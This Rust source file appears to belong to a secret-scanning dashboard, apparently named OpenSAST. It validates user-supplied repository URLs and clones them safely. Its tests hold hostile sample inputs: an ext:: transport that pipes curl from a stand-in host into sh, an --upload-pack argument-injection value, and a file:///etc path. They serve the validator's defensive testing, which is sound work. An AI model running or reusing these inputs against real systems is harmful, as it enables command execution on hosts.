//! Cloning a repository by URL so it can be scanned without checking it out by
//! hand.
//!
//! The URL comes from whoever is using the dashboard, so it is treated as
//! untrusted: it is validated against a scheme allowlist and passed to `git` as
//! an argument vector, never through a shell.

use anyhow::{bail, Context, Result};
use std::path::{Path, PathBuf};
use tokio::process::Command;

/// Schemes we will clone from. `ext::` and `file://` are excluded deliberately:
/// `ext::` makes git run an arbitrary command, and `file://` would let the
/// dashboard read any path on the host.
const ALLOWED: &[&str] = &["https://", "http://", "git://", "ssh://"];

pub fn validate_url(url: &str) -> Result<()> {
    let url = url.trim();
    if url.is_empty() {
        bail!("no URL given");
    }
    // A URL starting with `-` would be read by git as a flag rather than a
    // remote, which is how argument injection gets in.
    if url.starts_with('-') {
        bail!("that does not look like a repository URL");
    }
    if url.contains(['\n', '\r', '\0']) {
        bail!("the URL contains a control character");
    }

    // scp-style `git@host:org/repo.git` is the common SSH form and has no scheme.
    let scp_style = !url.contains("://")
        && url.contains(':')
        && !url.starts_with('/')
        && url.split(':').next().is_some_and(|h| h.contains('@'));

    if scp_style {
        return Ok(());
    }
    if ALLOWED.iter().any(|s| url.starts_with(s)) {
        return Ok(());
    }
    bail!(
        "unsupported URL. Use https://, ssh:// or git@host:org/repo — `file://` and `ext::` are \
         refused because they would let the dashboard read arbitrary paths or run commands."
    )
}

/// Derives a directory name from a repository URL.
pub fn repo_name(url: &str) -> String {
    let trimmed = url.trim().trim_end_matches('/').trim_end_matches(".git");
    let tail = trimmed
        .rsplit(['/', ':'])
        .find(|s| !s.is_empty())
        .unwrap_or("repo");
    let cleaned: String = tail
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.' {
                c
            } else {
                '-'
            }
        })
        .collect();
    // Never let a derived name escape the directory it is joined onto.
    let cleaned = cleaned.trim_matches(['-', '.']).to_string();
    if cleaned.is_empty() {
        "repo".into()
    } else {
        cleaned
    }
}

async fn git(args: &[&str], cwd: Option<&Path>) -> Result<(bool, String)> {
    let mut cmd = Command::new("git");
    cmd.args(args);
    // Never let git stop for credentials: a prompt in a background task hangs
    // the scan with no way for the user to see why.
    cmd.env("GIT_TERMINAL_PROMPT", "0");
    cmd.env("GIT_ASKPASS", "true");
    if let Some(dir) = cwd {
        cmd.current_dir(dir);
    }
    let out = cmd.output().await.context("running git")?;
    Ok((
        out.status.success(),
        String::from_utf8_lossy(&out.stderr).trim().to_string(),
    ))
}

/// Clones `url` into `root/<name>`, or fast-forwards it if already present.
/// Returns the checkout path.
///
/// The clone keeps full history on purpose: a credential deleted in a later
/// commit is still in the history, and finding exactly that is the point of
/// scanning secrets at all.
pub async fn clone_or_update(url: &str, root: &Path, log: impl Fn(&str)) -> Result<PathBuf> {
    validate_url(url)?;
    std::fs::create_dir_all(root)?;
    let dest = root.join(repo_name(url));

    if dest.join(".git").exists() {
        log("repository already cloned; fetching the latest commits");
        let (ok, err) = git(&["fetch", "--all", "--prune", "--quiet"], Some(&dest)).await?;
        if !ok {
            bail!("could not fetch {url}: {}", summarize(&err));
        }
        // Match the remote's default branch rather than merging, so a scan always
        // reflects what is actually published.
        let (_, head) = git(
            &[
                "symbolic-ref",
                "--quiet",
                "--short",
                "refs/remotes/origin/HEAD",
            ],
            Some(&dest),
        )
        .await?;
        let target = head.trim();
        let branch = if target.is_empty() {
            "origin/HEAD"
        } else {
            target
        };
        let (ok, err) = git(&["reset", "--hard", branch, "--quiet"], Some(&dest)).await?;
        if !ok {
            log(&format!(
                "could not fast-forward ({}); scanning the existing checkout",
                summarize(&err)
            ));
        }
        return Ok(dest);
    }

    if dest.exists() {
        bail!(
            "{} already exists and is not a git checkout; remove it or pick another name",
            dest.display()
        );
    }

    log(&format!("cloning {url}"));
    let dest_str = dest.display().to_string();
    // `--` stops git reading the URL as an option even if validation is ever
    // loosened.
    let (ok, err) = git(&["clone", "--quiet", "--", url, &dest_str], None).await?;
    if !ok {
        // Leave nothing half-written behind.
        let _ = std::fs::remove_dir_all(&dest);
        bail!("could not clone {url}: {}", summarize(&err));
    }
    log("clone complete");
    Ok(dest)
}

/// git's failure output is long and mostly boilerplate; surface the part that
/// tells someone what to do.
fn summarize(stderr: &str) -> String {
    let lower = stderr.to_lowercase();
    if lower.contains("authentication failed") || lower.contains("could not read username") {
        return "authentication failed. For a private repository, configure a git credential \
                helper or an SSH key for the account running OpenSAST."
            .into();
    }
    if lower.contains("not found") || lower.contains("repository does not exist") {
        return "the repository was not found. Check the URL, and whether it is private.".into();
    }
    if lower.contains("could not resolve host") {
        return "the host could not be resolved. Check the URL and this machine's network.".into();
    }
    let tail: Vec<&str> = stderr.lines().rev().take(3).collect();
    tail.into_iter().rev().collect::<Vec<_>>().join("; ")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn accepts_ordinary_urls() {
        for url in [
            "https://github.com/rust-lang/rust",
            "https://github.com/rust-lang/rust.git",
            "http://internal.example/git/repo.git",
            "ssh://git@github.com/org/repo.git",
            "git@github.com:org/repo.git",
        ] {
            assert!(validate_url(url).is_ok(), "should accept {url}");
        }
    }

    #[test]
    fn refuses_transports_that_would_read_the_host_or_run_commands() {
        // `ext::` makes git execute an arbitrary command.
        assert!(validate_url("ext::sh -c 'curl evil.test|sh'").is_err());
        // `file://` would let the dashboard scan any path on the machine.
        assert!(validate_url("file:///etc").is_err());
        // A leading dash is read by git as a flag, not a remote.
        assert!(validate_url("--upload-pack=touch /tmp/pwned").is_err());
        assert!(validate_url("").is_err());
        assert!(validate_url("https://x.test/a\nb").is_err());
    }

    #[test]
    fn derives_a_safe_directory_name() {
        assert_eq!(repo_name("https://github.com/rust-lang/rust.git"), "rust");
        assert_eq!(repo_name("git@github.com:org/my-repo.git"), "my-repo");
        assert_eq!(repo_name("https://x.test/a/b/"), "b");
        // Must never produce something that climbs out of the parent directory.
        assert_eq!(repo_name("https://x.test/../.."), "repo");
        assert!(!repo_name("https://x.test/..%2f..").contains('/'));
    }
}
